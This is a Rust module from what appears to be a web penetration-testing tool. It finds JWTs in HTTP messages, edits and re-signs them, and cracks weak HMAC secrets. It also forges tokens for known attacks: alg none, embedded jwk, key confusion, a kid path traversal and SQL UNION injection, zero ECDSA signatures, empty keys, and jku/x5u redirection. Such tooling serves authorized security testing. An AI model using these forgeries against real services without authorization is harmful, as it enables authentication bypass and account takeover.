//! What the JWT editor does, as pure functions: find the tokens of an HTTP
//! message, decode them for editing, sign the edited token again, check a
//! signature, forge the usual attacks, decrypt and encrypt (JWE), and put a
//! token back where the old one was. The desktop tab and the agent tools
//! both use these.
//!
//! Editing works on the token's own JSON text, so member order and number
//! spelling stay as they were, and a part that was not changed keeps its
//! exact bytes.

use std::path::Path;

use base64::Engine;
pub use webprobe_support::jose::{Key, is_encrypted, parse_key};
pub use webprobe_support::jwe::{self, Jwe, With};
pub use webprobe_support::jwt::Jwt;
pub use webprobe_support::jwt::compact;
use webprobe_support::jwt::{self, SignError, set_member};

const B64: base64::engine::GeneralPurpose = base64::engine::general_purpose::URL_SAFE_NO_PAD;

/// Most tokens listed for one message.
const MAX_TOKENS: usize = 32;

/// Why a token operation failed.
#[derive(Debug, thiserror::Error)]
pub enum JwtError {
    #[error("the {part} is not valid JSON: {source}")]
    Json {
        part: &'static str,
        source: serde_json::Error,
    },
    #[error("the header must be a JSON object")]
    NotAnObject,
    #[error("{0} is not an HMAC algorithm (HS256, HS384 or HS512)")]
    NotHmac(String),
    #[error("{0}")]
    Key(#[from] SignError),
    #[error("the word list could not be read: {0}")]
    Words(#[from] std::io::Error),
    #[error("this token is encrypted: decrypt it first")]
    Encrypted,
    #[error("{0} is \"jku\" or \"x5u\"")]
    NotAKeyUrl(String),
}

/// Where in a message a token sits.
#[derive(Clone, Debug, PartialEq, Eq)]
pub enum Location {
    /// `Authorization: Bearer`.
    Bearer,
    Header(String),
    Cookie(String),
    Query(String),
    /// The request line outside a parameter.
    Path,
    /// A body parameter or JSON member; empty when it has no name.
    Body(String),
}

impl Location {
    pub fn label(&self) -> String {
        match self {
            Location::Bearer => "Authorization bearer".to_string(),
            Location::Header(n) => format!("{n} header"),
            Location::Cookie(n) => format!("cookie {n}"),
            Location::Query(n) => format!("query parameter {n}"),
            Location::Path => "URL path".to_string(),
            Location::Body(n) if n.is_empty() => "body".to_string(),
            Location::Body(n) => format!("body parameter {n}"),
        }
    }
}

/// A token in a message: the bytes `start..end`.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct Found {
    pub start: usize,
    pub end: usize,
    pub location: Location,
    /// The signed token. For an encrypted one: its text and header, with no
    /// payload and no signature.
    pub jwt: Jwt,
    /// The token when it is encrypted (a JWE of five parts).
    pub jwe: Option<Jwe>,
}

impl Found {
    /// A token given by itself, outside a message.
    pub fn alone(token: &str) -> Option<Found> {
        let (jwt, jwe) = match Jwe::parse(token) {
            Some(jwe) => (shell_of(&jwe), Some(jwe)),
            None => (Jwt::parse(token)?, None),
        };
        Some(Found {
            start: 0,
            end: token.len(),
            location: Location::Body(String::new()),
            jwt,
            jwe,
        })
    }

    /// "HS256" for a signed token, "RSA-OAEP, A256GCM" for an encrypted one.
    pub fn algorithm(&self) -> String {
        match &self.jwe {
            Some(jwe) => format!("{}, {}", jwe.alg(), jwe.enc()),
            None => self.jwt.alg(),
        }
    }
}

/// What [`Found::jwt`] holds for an encrypted token.
fn shell_of(jwe: &Jwe) -> Jwt {
    Jwt {
        raw: jwe.raw.clone(),
        header: jwe.header().unwrap_or_default(),
        header_b64: jwe.header_b64.clone(),
        payload_b64: String::new(),
        signature_b64: String::new(),
    }
}

fn token_byte(b: u8) -> bool {
    b.is_ascii_alphanumeric() || matches!(b, b'_' | b'-' | b'.')
}

/// The token starting in the run `message[start..end]`, if any.
fn token_in(
    message: &[u8],
    mut start: usize,
    end: usize,
) -> Option<(usize, usize, Jwt, Option<Jwe>)> {
    // "%20eyJ..": the two hex digits of an escape are not the token's.
    if start > 0
        && message[start - 1] == b'%'
        && end - start > 2
        && message[start..start + 2].iter().all(u8::is_ascii_hexdigit)
    {
        start += 2;
    }
    // A name before the token ("v2.eyJ..") is left out.
    let from = (start..end.saturating_sub(2))
        .find(|&i| message[i..].starts_with(b"ey") && (i == start || message[i - 1] == b'.'))?;
    // A token has two dots, the last of which may end it (no signature); more
    // of them behind it are full stops.
    let run = &message[from..end];
    let kept = run.iter().rposition(|&b| b != b'.').map_or(0, |i| i + 1);
    let dots = run[..kept].iter().filter(|&&b| b == b'.').count();
    // Four dots: an encrypted token, whose last part is never empty.
    if dots == 4 {
        let jwe = Jwe::parse(std::str::from_utf8(&run[..kept]).ok()?)?;
        return Some((from, from + kept, shell_of(&jwe), Some(jwe)));
    }
    let to = from + kept + 2usize.checked_sub(dots)?;
    if to > end {
        return None;
    }
    let jwt = Jwt::parse(std::str::from_utf8(&message[from..to]).ok()?)?;
    Some((from, to, jwt, None))
}

/// The text after the last of `separators` in `text`, trimmed.
fn last_word<'a>(text: &'a str, separators: &[char]) -> &'a str {
    text.rsplit(|c| separators.contains(&c))
        .next()
        .unwrap_or(text)
        .trim()
}

/// Where the token at `start` sits in a message whose head is `head_len`.
fn location(message: &[u8], head_len: usize, start: usize) -> Location {
    if start >= head_len {
        // Only the text just before the token names it.
        let mut from = start.saturating_sub(128).max(head_len);
        while from < start && message[from] & 0xC0 == 0x80 {
            from += 1;
        }
        let before = String::from_utf8_lossy(&message[from..start]);
        if let Some(name) = before.strip_suffix('=') {
            return Location::Body(last_word(name, &['&', ';', '\n', ' ']).to_string());
        }
        // "name": "token"
        let json = before
            .strip_suffix('"')
            .map(str::trim_end)
            .and_then(|b| b.strip_suffix(':'))
            .map(str::trim_end)
            .and_then(|b| b.strip_suffix('"'))
            .map(|b| last_word(b, &['"']).to_string());
        return Location::Body(json.unwrap_or_default());
    }
    let line_from = message[..start]
        .iter()
        .rposition(|&b| b == b'\n')
        .map_or(0, |i| i + 1);
    let before = String::from_utf8_lossy(&message[line_from..start]);
    if line_from == 0 {
        return match before.strip_suffix('=') {
            Some(name) if before.contains('?') => {
                Location::Query(last_word(name, &['?', '&']).to_string())
            }
            _ => Location::Path,
        };
    }
    let (header, value) = before.split_once(':').unwrap_or((before.as_ref(), ""));
    let header = header.trim();
    if header.eq_ignore_ascii_case("authorization") && value.trim().eq_ignore_ascii_case("bearer") {
        return Location::Bearer;
    }
    if (header.eq_ignore_ascii_case("cookie") || header.eq_ignore_ascii_case("set-cookie"))
        && let Some(name) = value.strip_suffix('=')
    {
        return Location::Cookie(last_word(name, &[';']).to_string());
    }
    Location::Header(header.to_string())
}

/// Every token of a request or response, in the order they appear.
pub fn find(message: &[u8]) -> Vec<Found> {
    let mut found = Vec::new();
    let mut head_len = None;
    let mut i = 0;
    while i < message.len() && found.len() < MAX_TOKENS {
        if !token_byte(message[i]) {
            i += 1;
            continue;
        }
        let end = message[i..]
            .iter()
            .position(|&b| !token_byte(b))
            .map_or(message.len(), |n| i + n);
        // Shorter runs cannot be tokens (Jwt::parse's floor).
        if end - i >= 23
            && let Some((start, to, jwt, jwe)) = token_in(message, i, end)
        {
            // A WebSocket payload has no head: everything in it is body.
            let head_len = *head_len.get_or_insert_with(|| {
                let first = message.split(|&b| b == b'\n').next().unwrap_or_default();
                if first.windows(5).any(|w| w == b"HTTP/") {
                    webprobe_support::util::parse_http(message).head_len
                } else {
                    0
                }
            });
            found.push(Found {
                start,
                end: to,
                location: location(message, head_len, start),
                jwt,
                jwe,
            });
        }
        i = end;
    }
    found
}

/// `message` with the token at `at` replaced by `token`. A Content-Length
/// that matched the old body follows the new one; anything else is left as
/// the tester wrote it.
pub fn replace(message: &[u8], at: &Found, token: &str) -> Vec<u8> {
    if at.end > message.len() || at.start > at.end {
        return message.to_vec();
    }
    let mut out = message[..at.start].to_vec();
    out.extend_from_slice(token.as_bytes());
    out.extend_from_slice(&message[at.end..]);
    let head_len = webprobe_support::util::parse_http(message).head_len;
    if at.start < head_len {
        return out;
    }
    let old = message.len() - head_len;
    let new = out.len() - head_len;
    let mut from = 0;
    for line in message[..head_len].split_inclusive(|&b| b == b'\n') {
        let to = from + line.len();
        if let Some(colon) = line.iter().position(|&b| b == b':')
            && line[..colon].eq_ignore_ascii_case(b"content-length")
        {
            let value = String::from_utf8_lossy(&line[colon + 1..]);
            let digits = value.trim();
            if digits.parse::<usize>() == Ok(old) {
                let at = from + colon + 1 + value.find(digits).unwrap_or(0);
                out.splice(at..at + digits.len(), new.to_string().into_bytes());
            }
            break;
        }
        from = to;
    }
    out
}

/// Compact JSON indented for reading.
fn indented(compact: &str) -> String {
    let mut out = String::with_capacity(compact.len() * 2);
    let (mut quoted, mut escaped, mut depth) = (false, false, 0usize);
    let mut chars = compact.chars().peekable();
    let line = |out: &mut String, depth: usize| {
        out.push('\n');
        out.extend(std::iter::repeat_n(' ', depth * 2));
    };
    while let Some(c) = chars.next() {
        if quoted {
            out.push(c);
            if escaped {
                escaped = false;
            } else if c == '\\' {
                escaped = true;
            } else if c == '"' {
                quoted = false;
            }
            continue;
        }
        match c {
            '{' | '[' => {
                out.push(c);
                match chars.peek() {
                    Some('}' | ']') => out.extend(chars.next()),
                    _ => {
                        depth += 1;
                        line(&mut out, depth);
                    }
                }
            }
            '}' | ']' => {
                depth = depth.saturating_sub(1);
                line(&mut out, depth);
                out.push(c);
            }
            ',' => {
                out.push(c);
                line(&mut out, depth);
            }
            ':' => out.push_str(": "),
            _ => {
                quoted = c == '"';
                out.push(c);
            }
        }
    }
    out
}

fn part_text(b64: &str) -> String {
    let bytes = B64.decode(b64.trim_end_matches('=')).unwrap_or_default();
    String::from_utf8_lossy(&bytes).into_owned()
}

/// The header as indented JSON.
pub fn header_text(t: &Jwt) -> String {
    let text = part_text(&t.header_b64);
    compact(&text).map_or(text, |c| indented(&c))
}

/// The claims as indented JSON; a payload that is not JSON as it is.
pub fn claims_text(t: &Jwt) -> String {
    let text = part_text(&t.payload_b64);
    compact(&text).map_or(text, |c| indented(&c))
}

/// The protected header of an encrypted token as indented JSON.
pub fn jwe_header_text(jwe: &Jwe) -> String {
    let text = jwe.header_text();
    compact(&text).map_or(text, |c| indented(&c))
}

/// The plaintext of an encrypted token.
pub fn decrypt(jwe: &Jwe, with: With<'_>) -> Result<Vec<u8>, JwtError> {
    Ok(jwe::decrypt(jwe, with)?)
}

/// An encrypted token for `plaintext`. `header` is the protected header as
/// JSON text naming "alg" and "enc"; see [`jwe::encrypt`].
pub fn encrypt(header: &str, plaintext: &[u8], with: With<'_>) -> Result<String, JwtError> {
    Ok(jwe::encrypt(header, plaintext, with)?)
}

/// A header for encrypting with `alg` and `enc`: the old header with the two
/// set, or a new one. "cty" says the plaintext is itself a token.
pub fn jwe_header(old: Option<&str>, alg: &str, enc: &str, nested: bool) -> String {
    let json = |text: &str| serde_json::Value::from(text).to_string();
    let base = old
        .and_then(|o| compact(o).ok())
        .filter(|o| o.starts_with('{'))
        .unwrap_or_else(|| "{}".to_string());
    let mut head = set_member(&base, "alg", &json(alg));
    head = set_member(&head, "enc", &json(enc));
    if nested && !head.contains("\"cty\":") {
        head = set_member(&head, "cty", &json("JWT"));
    }
    indented(&head)
}

/// How the edited token is signed.
#[derive(Clone, Copy)]
pub enum Signer<'a> {
    /// The signature stays as it was (it will not verify if a part changed).
    Keep,
    /// alg "none" and an empty signature.
    Unsigned,
    Secret {
        alg: &'a str,
        secret: &'a [u8],
    },
    Key {
        alg: &'a str,
        key: &'a Key,
    },
}

fn hmac_alg(alg: &str) -> bool {
    matches!(alg, "HS256" | "HS384" | "HS512")
}

/// The token with the edited `header` and `claims`, signed as `signer` says.
/// With nothing changed and the signature kept this is the old token.
pub fn rebuild(
    t: &Jwt,
    header: &str,
    claims: &str,
    signer: Signer<'_>,
) -> Result<String, JwtError> {
    let mut head = compact(header).map_err(|source| JwtError::Json {
        part: "header",
        source,
    })?;
    if !head.starts_with('{') {
        return Err(JwtError::NotAnObject);
    }
    let alg = match signer {
        Signer::Keep => None,
        Signer::Unsigned => Some("none"),
        Signer::Secret { alg, .. } if !hmac_alg(alg) => {
            return Err(JwtError::NotHmac(alg.to_string()));
        }
        Signer::Secret { alg, .. } | Signer::Key { alg, .. } => Some(alg),
    };
    if let Some(alg) = alg {
        head = set_member(&head, "alg", &serde_json::Value::from(alg).to_string());
    }
    let head_b64 = if compact(&part_text(&t.header_b64)).is_ok_and(|old| old == head) {
        t.header_b64.clone()
    } else {
        B64.encode(head)
    };
    let payload_b64 = if claims == claims_text(t) {
        t.payload_b64.clone()
    } else {
        let new = compact(claims).map_err(|source| JwtError::Json {
            part: "claims",
            source,
        })?;
        if compact(&part_text(&t.payload_b64)).is_ok_and(|old| old == new) {
            t.payload_b64.clone()
        } else {
            B64.encode(new)
        }
    };
    let input = format!("{head_b64}.{payload_b64}");
    let signature = match signer {
        Signer::Keep => t.signature_b64.clone(),
        Signer::Unsigned => String::new(),
        Signer::Secret { alg, secret } => B64.encode(
            jwt::hmac_for(alg, secret, input.as_bytes())
                .ok_or_else(|| JwtError::NotHmac(alg.to_string()))?,
        ),
        Signer::Key { alg, key } => B64.encode(key.sign(alg, input.as_bytes())?),
    };
    Ok(format!("{input}.{signature}"))
}

/// Whether `secret` made the token's HMAC signature.
pub fn verify_secret(t: &Jwt, secret: &[u8]) -> Result<bool, JwtError> {
    let alg = t.alg();
    let mac = jwt::hmac_for(&alg, secret, t.signing_input().as_bytes())
        .ok_or_else(|| JwtError::NotHmac(alg.clone()))?;
    Ok(mac == t.signature())
}

/// Whether the key's private half made the token's signature.
pub fn verify_key(t: &Jwt, key: &Key) -> Result<bool, JwtError> {
    Ok(key.verify(&t.alg(), t.signing_input().as_bytes(), &t.signature())?)
}

/// An attack that turns one token into a forged one in one step.
#[derive(Clone, Copy)]
pub enum Attack<'a> {
    /// alg "none" in three spellings.
    NoneAlgorithm,
    /// The signer's public key in the "jwk" header: WebProbe's test key, or
    /// a key of the tester's.
    EmbeddedJwk { key: Option<&'a Key> },
    /// HS256 keyed with the server's public key. `pem` is the key's text
    /// when it was given as PEM, tried as it is too.
    Confusion {
        public: &'a Key,
        pem: Option<&'a str>,
    },
    /// A "kid" header that leads the server to a key the tester knows.
    Kid {
        kid: Option<&'a str>,
        secret: &'a [u8],
    },
    /// An ECDSA signature of zeros (CVE-2022-21449).
    ZeroSignature,
    /// HS256, HS384 and HS512 keyed with the empty key (CVE-2019-20933 and
    /// its like: a server that looks a key up and signs with nothing).
    EmptyKey,
    /// A "jku" or "x5u" header that sends the server to `url` for the key.
    /// With a private key of the tester's the token is signed with it and
    /// [`Forged::serve`] is the key set to put at `url`; without one the
    /// signature is kept, which is enough to see whether the server fetches
    /// the URL (a Collaborator address).
    KeyUrl {
        header: &'a str,
        url: &'a str,
        key: Option<&'a Key>,
    },
}

/// A forged token and what makes it one.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct Forged {
    pub label: String,
    pub token: String,
    /// What the attack needs served at its URL: a JWK set.
    pub serve: Option<String>,
}

fn forged(label: impl Into<String>, token: String) -> Forged {
    Forged {
        label: label.into(),
        token,
        serve: None,
    }
}

/// The "kid" a key of the tester's goes by, made from the SHA-256 of its
/// public half: the same key always has the same one.
fn kid_of(key: &Key) -> String {
    use sha2::Digest;
    let digest = sha2::Sha256::digest(key.public_der());
    format!("webprobe-{}", &B64.encode(digest)[..12])
}

/// HS256 under `secret`, with `kid` added to the token's header.
fn hs256_kid(t: &Jwt, kid: &str, secret: &[u8]) -> Result<String, JwtError> {
    let head = compact(&header_text(t)).map_err(|source| JwtError::Json {
        part: "header",
        source,
    })?;
    let head = set_member(&head, "kid", &serde_json::Value::from(kid).to_string());
    rebuild(
        t,
        &head,
        &claims_text(t),
        Signer::Secret {
            alg: "HS256",
            secret,
        },
    )
}

/// The forged tokens of one attack.
pub fn attack(t: &Jwt, attack: Attack<'_>) -> Result<Vec<Forged>, JwtError> {
    Ok(match attack {
        Attack::NoneAlgorithm => jwt::none_variants(t)
            .into_iter()
            .zip(["nonE", "None", "none"])
            .map(|(token, alg)| forged(format!("alg {alg}, no signature"), token))
            .collect(),
        Attack::EmbeddedJwk { key: None } => {
            let token = jwt::jwk_variant(t)
                .ok_or_else(|| SignError::from("WebProbe's test key could not sign"))?;
            vec![forged("embedded jwk (WebProbe's test key)", token)]
        }
        Attack::EmbeddedJwk { key: Some(key) } => {
            let alg = key.algorithms()[0];
            let head = compact(&header_text(t)).map_err(|source| JwtError::Json {
                part: "header",
                source,
            })?;
            let head = set_member(&head, "jwk", &key.public_jwk().to_string());
            let token = rebuild(t, &head, &claims_text(t), Signer::Key { alg, key })?;
            vec![forged(format!("embedded jwk ({alg}, your key)"), token)]
        }
        Attack::Confusion { public, pem } => {
            let der = public.public_der();
            let spki = public.public_pem();
            let mut secrets: Vec<(&str, Vec<u8>)> = vec![
                ("public key PEM", spki.clone().into_bytes()),
                (
                    "public key PEM without the last line break",
                    spki.trim_end().as_bytes().to_vec(),
                ),
                ("public key DER", der),
            ];
            if let Some(pem) = pem.filter(|p| p.contains("-----BEGIN"))
                && secrets.iter().all(|(_, s)| s != pem.as_bytes())
            {
                secrets.insert(0, ("the PEM as given", pem.as_bytes().to_vec()));
            }
            secrets
                .into_iter()
                .map(|(what, secret)| {
                    let token = rebuild(
                        t,
                        &header_text(t),
                        &claims_text(t),
                        Signer::Secret {
                            alg: "HS256",
                            secret: &secret,
                        },
                    )?;
                    Ok(forged(format!("HS256 keyed with the {what}"), token))
                })
                .collect::<Result<_, JwtError>>()?
        }
        Attack::Kid {
            kid: Some(kid),
            secret,
        } => vec![forged("your kid and secret", hs256_kid(t, kid, secret)?)],
        Attack::Kid { kid: None, .. } => vec![
            forged(
                "kid path to /dev/null, empty key",
                hs256_kid(t, "../../../../../../../dev/null", b"")?,
            ),
            forged(
                "kid SQL UNION returning the key \"webprobe\"",
                hs256_kid(t, "x' UNION SELECT 'webprobe'-- -", b"webprobe")?,
            ),
        ],
        Attack::EmptyKey => ["HS256", "HS384", "HS512"]
            .into_iter()
            .map(|alg| {
                let token = rebuild(
                    t,
                    &header_text(t),
                    &claims_text(t),
                    Signer::Secret { alg, secret: b"" },
                )?;
                Ok(forged(format!("{alg} keyed with the empty key"), token))
            })
            .collect::<Result<_, JwtError>>()?,
        Attack::KeyUrl { header, url, key } => {
            if !matches!(header, "jku" | "x5u") {
                return Err(JwtError::NotAKeyUrl(header.to_string()));
            }
            let Some(key) = key else {
                return Ok(vec![forged(
                    format!("{header} set to your URL, signature kept"),
                    jwt::header_url_variant(t, header, url),
                )]);
            };
            let alg = key.algorithms()[0];
            let kid = kid_of(key);
            let json = |text: &str| serde_json::Value::from(text).to_string();
            let head = compact(&header_text(t)).map_err(|source| JwtError::Json {
                part: "header",
                source,
            })?;
            let head = set_member(&head, header, &json(url));
            let head = set_member(&head, "kid", &json(&kid));
            let token = rebuild(t, &head, &claims_text(t), Signer::Key { alg, key })?;
            let mut jwk = key.public_jwk();
            jwk["kid"] = kid.into();
            jwk["use"] = "sig".into();
            jwk["alg"] = alg.into();
            let mut made = forged(format!("{header} to your URL ({alg}, your key)"), token);
            // An x5u wants a certificate chain there, which only the tester
            // can make; the key set is what a jku serves.
            made.serve =
                (header == "jku").then(|| serde_json::json!({ "keys": [jwk] }).to_string());
            vec![made]
        }
        Attack::ZeroSignature => {
            let own = t.alg();
            let (alg, len) = match own.as_str() {
                "ES384" => ("ES384", 96),
                "ES512" => ("ES512", 132),
                _ => ("ES256", 64),
            };
            let head = compact(&header_text(t)).map_err(|source| JwtError::Json {
                part: "header",
                source,
            })?;
            let head = set_member(&head, "alg", &serde_json::Value::from(alg).to_string());
            let unsigned = rebuild(t, &head, &claims_text(t), Signer::Keep)?;
            let input = unsigned.rsplit_once('.').map_or("", |(input, _)| input);
            vec![forged(
                format!("{alg} with a signature of zeros"),
                format!("{input}.{}", B64.encode(vec![0u8; len])),
            )]
        }
    })
}

/// What a weak-secret run found.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct Cracked {
    pub secret: Option<String>,
    /// Words in the list.
    pub words: usize,
}

/// Try the words of `list` (one a line), or without one the built-in list,
/// as the token's HMAC secret. Ends early, with nothing found, once `stopped`
/// says so.
pub fn crack(
    t: &Jwt,
    list: Option<&Path>,
    stopped: &dyn Fn() -> bool,
) -> Result<Cracked, JwtError> {
    let alg = t.alg();
    if !hmac_alg(&alg) {
        return Err(JwtError::NotHmac(alg));
    }
    Ok(match list {
        Some(path) => {
            let text = webprobe_support::util::read_text_file_capped(
                path,
                webprobe_support::util::MAX_TEXT_FILE_BYTES,
            )?;
            Cracked {
                secret: jwt::weak_secret(t, text.lines().take_while(|_| !stopped())),
                words: text.lines().count(),
            }
        }
        None => {
            let words = jwt::secrets();
            Cracked {
                secret: jwt::weak_secret(
                    t,
                    words.iter().map(String::as_str).take_while(|_| !stopped()),
                ),
                words: words.len(),
            }
        }
    })
}

#[cfg(test)]
mod tests {
    use super::*;

    // HMAC vectors made with Python's hmac module.
    const ALICE: &str = concat!(
        "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9",
        ".",
        "eyJzdWIiOiJhbGljZSIsImFkbWluIjpmYWxzZX0",
        ".",
        "p5Mus55cZcSzfRV3lM0GbOiQTAx1egOxVPXF1CIlARY"
    );
    const ADMIN: &str = concat!(
        "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9",
        ".",
        "eyJzdWIiOiJhbGljZSIsImFkbWluIjp0cnVlfQ",
        ".",
        "Sr2PPbAHlEX9vnT3HoT4PN2kO0UEVUb8H7_P3otEBHQ"
    );
    const ADMIN_384: &str = concat!(
        "eyJhbGciOiJIUzM4NCIsInR5cCI6IkpXVCJ9",
        ".",
        "eyJzdWIiOiJhbGljZSIsImFkbWluIjp0cnVlfQ",
        ".",
        "sE7EzSm9pLpBPn7lRuTTG1EL0Dzo1v4wV8WDEZsR_BJgwkr7DMsQBiRKAuh3vIx-"
    );
    const EC_JWK: &str = r#"{"kty":"EC","crv":"P-256","x":"axfR8uEsQkf4vOblY6RA8ncDfYEt6zOg9KE5RdiYwpY","y":"T-NC4v4af5uO5-tKfA-eFivOM1drMV7Oy7ZAaDe_UfU","d":"AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAE"}"#;

    fn alice() -> Jwt {
        Jwt::parse(ALICE).unwrap()
    }

    fn secret<'a>(alg: &'a str, secret: &'a str) -> Signer<'a> {
        Signer::Secret {
            alg,
            secret: secret.as_bytes(),
        }
    }

    #[test]
    fn tokens_are_found_where_they_travel() {
        let request = format!(
            "POST /a?jwt={ALICE}&x=1 HTTP/1.1\r\nHost: h.test\r\nAuthorization: Bearer {ALICE}\r\n\
             Cookie: a=1; session={ALICE}\r\nX-Id: v2.{ALICE}\r\n\r\nid_token={ALICE}&{{\"access\": \"{ALICE}\"}} end {ALICE}."
        );
        let found = find(request.as_bytes());
        let places: Vec<String> = found.iter().map(|f| f.location.label()).collect();
        assert_eq!(
            places,
            [
                "query parameter jwt",
                "Authorization bearer",
                "cookie session",
                "X-Id header",
                "body parameter id_token",
                "body parameter access",
                "body",
            ]
        );
        for f in &found {
            assert_eq!(&request[f.start..f.end], ALICE);
        }
        assert!(find(b"GET /eyJhbGci HTTP/1.1\r\n\r\n").is_empty());
        // Without a signature the last dot is the token's; more are not.
        let unsigned = format!("{}.", ALICE.rsplit_once('.').unwrap().0);
        let text = format!("GET / HTTP/1.1\r\n\r\n{unsigned}... {ALICE}...");
        let found = find(text.as_bytes());
        let raw: Vec<&str> = found.iter().map(|f| &text[f.start..f.end]).collect();
        assert_eq!(raw, [unsigned.as_str(), ALICE]);
        // A long run of dots is read once.
        let started = std::time::Instant::now();
        let dots = format!("GET / HTTP/1.1\r\n\r\n{ALICE}{}", ".".repeat(1_000_000));
        assert_eq!(find(dots.as_bytes()).len(), 1);
        assert!(started.elapsed() < std::time::Duration::from_secs(60));
    }

    #[test]
    fn an_unchanged_token_is_not_rewritten() {
        let t = alice();
        let same = rebuild(&t, &header_text(&t), &claims_text(&t), Signer::Keep).unwrap();
        assert_eq!(same, ALICE);
        // Re-signed with the right secret it is the same token too.
        let again = rebuild(
            &t,
            &header_text(&t),
            &claims_text(&t),
            secret("HS256", "secret"),
        )
        .unwrap();
        assert_eq!(again, ALICE);
    }

    #[test]
    fn edited_claims_are_signed_kept_or_left_unsigned() {
        let t = alice();
        let claims = claims_text(&t).replace("false", "true");
        let signed = rebuild(&t, &header_text(&t), &claims, secret("HS256", "secret")).unwrap();
        assert_eq!(signed, ADMIN);
        let other = rebuild(&t, &header_text(&t), &claims, secret("HS384", "other")).unwrap();
        assert_eq!(other, ADMIN_384);
        let kept = rebuild(&t, &header_text(&t), &claims, Signer::Keep).unwrap();
        assert!(kept.ends_with(&format!(".{}", t.signature_b64)));
        assert!(kept.starts_with(ADMIN.rsplit_once('.').unwrap().0));
        let none = rebuild(&t, &header_text(&t), &claims, Signer::Unsigned).unwrap();
        assert!(none.ends_with('.'), "{none}");
        assert_eq!(Jwt::parse(&none).unwrap().alg(), "none");
        assert!(rebuild(&t, "[1]", &claims, Signer::Keep).is_err());
        assert!(rebuild(&t, &header_text(&t), "{nope", Signer::Keep).is_err());
        assert!(matches!(
            rebuild(&t, &header_text(&t), &claims, secret("RS256", "s")),
            Err(JwtError::NotHmac(_))
        ));
    }

    #[test]
    fn a_secret_and_a_key_verify_what_they_signed() {
        let t = alice();
        assert!(verify_secret(&t, b"secret").unwrap());
        assert!(!verify_secret(&t, b"Secret").unwrap());
        let key = parse_key(EC_JWK).unwrap();
        let signed = rebuild(
            &t,
            &header_text(&t),
            &claims_text(&t),
            Signer::Key {
                alg: "ES256",
                key: &key,
            },
        )
        .unwrap();
        let signed = Jwt::parse(&signed).unwrap();
        assert_eq!(signed.alg(), "ES256");
        assert!(verify_key(&signed, &key).unwrap());
        assert!(
            verify_key(&t, &key).is_err(),
            "HS256 does not fit an EC key"
        );
    }

    #[test]
    fn each_attack_makes_its_token_in_one_step() {
        let t = alice();
        let key = parse_key(EC_JWK).unwrap();
        let none = attack(&t, Attack::NoneAlgorithm).unwrap();
        assert_eq!(none.len(), 3);

        let embedded = attack(&t, Attack::EmbeddedJwk { key: Some(&key) }).unwrap();
        let e = Jwt::parse(&embedded[0].token).unwrap();
        assert_eq!(e.header["jwk"], key.public_jwk());
        assert!(!e.jwk_has_private_key());
        assert!(verify_key(&e, &key).unwrap());
        let ours = attack(&t, Attack::EmbeddedJwk { key: None }).unwrap();
        assert_eq!(Jwt::parse(&ours[0].token).unwrap().alg(), "RS256");

        let pem = key.public_pem();
        let confused = attack(
            &t,
            Attack::Confusion {
                public: &key,
                pem: Some(&pem),
            },
        )
        .unwrap();
        assert_eq!(confused.len(), 3, "the given PEM is one of the three");
        let first = Jwt::parse(&confused[0].token).unwrap();
        assert!(verify_secret(&first, pem.as_bytes()).unwrap());

        let kid = attack(
            &t,
            Attack::Kid {
                kid: None,
                secret: b"",
            },
        )
        .unwrap();
        let null = Jwt::parse(&kid[0].token).unwrap();
        assert!(verify_secret(&null, b"").unwrap());
        assert!(null.header["kid"].as_str().unwrap().ends_with("/dev/null"));
        let own = attack(
            &t,
            Attack::Kid {
                kid: Some("k1"),
                secret: b"abc",
            },
        )
        .unwrap();
        assert!(verify_secret(&Jwt::parse(&own[0].token).unwrap(), b"abc").unwrap());

        let zero = attack(&t, Attack::ZeroSignature).unwrap();
        let z = Jwt::parse(&zero[0].token).unwrap();
        assert_eq!(z.alg(), "ES256");
        assert_eq!(z.signature(), vec![0; 64]);
        assert_eq!(z.payload_b64, t.payload_b64);
    }

    #[test]
    fn a_weak_secret_is_found_in_a_chosen_list() {
        let dir = std::env::temp_dir().join(format!("webprobe-jwt-words-{}", std::process::id()));
        std::fs::create_dir_all(&dir).unwrap();
        let list = dir.join("words.txt");
        std::fs::write(&list, "one\r\nsecret\r\nthree\r\n").unwrap();
        let got = crack(&alice(), Some(&list), &|| false).unwrap();
        std::fs::remove_dir_all(&dir).ok();
        assert_eq!(got.secret.as_deref(), Some("secret"));
        assert_eq!(got.words, 3);
        assert!(crack(&alice(), None, &|| false).unwrap().secret.is_some());
        assert!(crack(&alice(), None, &|| true).unwrap().secret.is_none());
    }

    #[test]
    fn a_token_is_written_back_with_the_content_length_that_matched() {
        let body = format!("t={ALICE}");
        let request = format!(
            "POST / HTTP/1.1\r\nHost: h.test\r\nContent-Length: {}\r\n\r\n{body}",
            body.len()
        );
        let found = find(request.as_bytes()).remove(0);
        let out = String::from_utf8(replace(request.as_bytes(), &found, "new")).unwrap();
        assert_eq!(
            out,
            "POST / HTTP/1.1\r\nHost: h.test\r\nContent-Length: 5\r\n\r\nt=new"
        );
        // A length the tester set wrong on purpose stays.
        let wrong = request.replace(&format!("Length: {}", body.len()), "Length: 1");
        let found = find(wrong.as_bytes()).remove(0);
        let out = String::from_utf8(replace(wrong.as_bytes(), &found, "new")).unwrap();
        assert!(out.contains("Length: 1\r\n"), "{out}");
    }

    /// The token of RFC 7516 appendix A.3 with its key and plaintext, from
    /// the RFC's text (`scripts/jose-rfc-vectors.py`).
    fn rfc_7516_a3() -> (String, Vec<u8>, String) {
        let all: serde_json::Value =
            serde_json::from_str(include_str!("../../support/src/jwe_rfc_vectors.json")).unwrap();
        let case = &all["rfc7516_a"][2];
        assert_eq!(case["section"], "A.3");
        let key = B64.decode(case["jwk"]["k"].as_str().unwrap()).unwrap();
        (
            case["compact"].as_str().unwrap().to_string(),
            key,
            case["plaintext"].as_str().unwrap().to_string(),
        )
    }

    #[test]
    fn an_encrypted_token_is_found_decrypted_and_put_back_encrypted_again() {
        let (token, key, plaintext) = rfc_7516_a3();
        let message = format!(
            "GET / HTTP/1.1\r\nHost: h.test\r\nCookie: a=1; session={token}; b={ALICE}\r\n\r\n"
        );
        let found = find(message.as_bytes());
        assert_eq!(found.len(), 2);
        let at = &found[0];
        assert_eq!(at.location, Location::Cookie("session".into()));
        assert_eq!(at.algorithm(), "A128KW, A128CBC-HS256");
        assert_eq!(&message[at.start..at.end], token);
